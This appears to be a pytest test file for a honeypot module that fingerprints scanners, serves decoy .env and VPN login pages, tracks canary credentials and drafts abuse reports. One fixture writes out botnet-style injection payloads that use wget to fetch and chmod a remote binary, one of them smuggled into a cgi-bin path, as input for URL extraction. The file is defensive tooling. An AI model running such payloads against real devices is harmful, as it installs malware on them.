from plughub import honeypot as hp


def test_wants_only_bare_ip_when_domain_known():
    names = {"home.example.com"}
    assert hp.wants("122.116.1.1:9443", names)
    assert hp.wants(None, names)
    assert not hp.wants("Home.Example.com:9443", names)
    assert not hp.wants("1.2.3.4", set())  # 還不知道家裡網址：不設陷阱


def test_fingerprint_same_tool_same_id():
    a = [("Host", "1.1.1.1"), ("User-Agent", "zgrab/0.x"), ("Accept", "*/*")]
    b = [("Host", "2.2.2.2"), ("User-Agent", "zgrab/0.x"), ("Accept", "*/*")]
    c = [("User-Agent", "curl/8")]
    assert hp.fingerprint(a)[0] == hp.fingerprint(b)[0] != hp.fingerprint(c)[0]


def test_find_urls_from_exploit():
    body = "cmd=cd /tmp; wget http://45.1.2.3/bins/x86 -O a; chmod 777 a"
    path = "/cgi-bin/;busybox wget 91.9.9.9:8080/m.sh"
    urls = hp.find_urls(path, body)
    assert "http://45.1.2.3/bins/x86" in urls
    assert "91.9.9.9:8080/m.sh" in urls


def test_record_creds_canary_and_groups(tmp_path):
    t = [1000.0]
    trap = hp.Trap(tmp_path, clock=lambda: t[0])
    found, visits = [], []
    trap.on_find = lambda *a: found.append(a)
    trap.on_visit = lambda *a: visits.append(a)
    h1 = [("User-Agent", "botA"), ("Accept", "*/*")]
    trap.record("5.5.5.5", "GET", "/.env", "", h1, b"", "", "env", "122.1.1.1")
    tok = trap._give("5.5.5.5", hp.fingerprint(h1)[0], "/.env")
    t[0] += 3600
    h2 = [("User-Agent", "botB")]
    e = trap.record("6.6.6.6", "POST", "/admin/login", "", h2, f"username=ops&password={tok}".encode(), "application/x-www-form-urlencoded", "login", "122.1.1.1")
    assert e["cred"] == ["ops", tok]
    assert e["canary"][0]["from"] == "5.5.5.5"
    assert found and found[0][0] == "canary" and "換了 IP" in found[0][3]
    assert visits[-1] == ("6.6.6.6", "canary", "/admin/login")
    fa, fb = hp.fingerprint(h1)[0], hp.fingerprint(h2)[0]
    assert fa in trap.groups[fb]["link"] and fb in trap.groups[fa]["link"]
    st = trap.status(lambda ip: None, lambda i: "scan")
    assert st["week"] == 2 and st["canary"][0]["ip"] == "6.6.6.6"
    r = trap.report("6.6.6.6", {"abuse": "abuse@isp.example"})
    assert r["to"] == "abuse@isp.example" and "against 122.1.1.1" in r["body"] and "decoy" in r["body"]
    trap.save(force=True)
    again = hp.Trap(tmp_path)
    assert len(again.events) == 2 and tok in again.canaries


def test_respond_pages(tmp_path, monkeypatch):
    from starlette.testclient import TestClient

    trap = hp.Trap(tmp_path)
    monkeypatch.setattr(hp, "SLOW_STEP", 0.0)
    monkeypatch.setattr(hp, "SLOW_STEPS", 2)

    async def app(scope, receive, send):
        from starlette.requests import Request

        resp = await trap.respond(Request(scope, receive))
        await resp(scope, receive, send)

    c = TestClient(app)
    r = c.get("/.env", headers={"Host": "122.1.1.1:9443"})
    assert "ADMIN_PASSWORD=hp7" in r.text and "https://122.1.1.1" in r.text
    assert "SSL-VPN" in c.get("/remote/login").text
    assert c.post("/remote/logincheck", data={"username": "admin", "credential": "123456"}).status_code == 200
    assert c.get("/random/thing").status_code == 200  # 慢慢給
    assert any(e.get("cred") == ["admin", "123456"] for e in trap.events)
